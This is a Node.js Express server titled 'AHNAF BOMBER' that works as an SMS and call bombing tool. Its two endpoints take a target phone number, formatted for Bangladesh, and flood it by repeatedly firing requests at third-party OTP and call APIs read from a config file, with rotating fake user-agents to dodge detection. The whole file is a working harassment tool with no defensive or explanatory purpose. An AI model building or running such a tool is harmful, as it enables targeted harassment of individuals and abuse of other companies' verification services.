const express = require('express');
const axios = require('axios');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// Load API configs
const apisConfig = JSON.parse(fs.readFileSync(path.join(__dirname, 'data', 'apis.json'), 'utf8'));

function getRandomUA() {
  const agents = [
    'Mozilla/5.0 (Linux; Android 13; SM-S901B) AppleWebKit/537.36',
    'Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36',
    'Mozilla/5.0 (Linux; Android 14; OnePlus 12) AppleWebKit/537.36',
    'Mozilla/5.0 (iPhone14,6; iOS 16.2) AppleWebKit/605.1.15',
    'Mozilla/5.0 (Linux; Android 13; Redmi Note 12) AppleWebKit/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
  ];
  return agents[Math.floor(Math.random() * agents.length)];
}

function formatNumber(num) {
  let clean = num.replace(/\D/g, '');
  if (clean.startsWith('880')) clean = clean.slice(2);
  else if (clean.startsWith('88')) clean = clean.slice(2);
  else if (clean.startsWith('0')) clean = clean.slice(1);
  if (clean.length === 10) clean = '0' + clean;
  return clean;
}

// === SMS BOMB ===
app.post('/api/bomb/sms', async (req, res) => {
  const { number, amount, delay } = req.body;
  if (!number) return res.status(400).json({ error: 'Number required' });

  const target = formatNumber(number);
  const count = Math.min(parseInt(amount) || 30, 100);
  const wait = Math.max(parseInt(delay) || 1, 1);

  res.json({ status: 'started', message: `Bombing ${target}`, total: count });

  for (let i = 0; i < count; i++) {
    const promises = apisConfig.sms.map(async (api) => {
      try {
        let url = api.url.replace('*****', target.slice(-10)).replace('{phone}', target.slice(-10)).replace('{full}', '88' + target.slice(-10));
        let body = (api.body || '').replace('*****', target.slice(-10)).replace('{phone}', target.slice(-10)).replace('{full}', '88' + target.slice(-10));
        const headers = { ...(api.headers || {}), 'User-Agent': getRandomUA() };
        const config = { method: api.method || 'GET', url, headers, timeout: 8000 };
        if (body && (api.method || 'GET').toUpperCase() === 'POST') {
          config.data = body;
          if (typeof body === 'string' && body.startsWith('{')) { try { config.data = JSON.parse(body); } catch(e) {} }
        }
        await axios(config);
        return true;
      } catch (e) { return false; }
    });
    await Promise.allSettled(promises);
    if (i < count - 1) await new Promise(r => setTimeout(r, wait * 1000));
  }
});

// === CALL BOMB ===
app.post('/api/bomb/call', async (req, res) => {
  const { number, amount, delay } = req.body;
  if (!number) return res.status(400).json({ error: 'Number required' });

  const target = formatNumber(number);
  const count = Math.min(parseInt(amount) || 30, 50);
  const wait = Math.max(parseInt(delay) || 3, 2);

  res.json({ status: 'started', message: `Call bombing ${target}`, total: count });

  for (let i = 0; i < count; i++) {
    const promises = apisConfig.call.map(async (api) => {
      try {
        let url = api.url.replace('*****', target.slice(-10)).replace('{full}', '88' + target.slice(-10));
        await axios({ method: api.method || 'GET', url, headers: { 'User-Agent': getRandomUA(), ...(api.headers || {}) }, timeout: 10000 });
        return true;
      } catch (e) { return false; }
    });
    await Promise.allSettled(promises);
    if (i < count - 1) await new Promise(r => setTimeout(r, wait * 1000));
  }
});

app.listen(PORT, () => console.log(`AHNAF BOMBER running on port ${PORT}`));
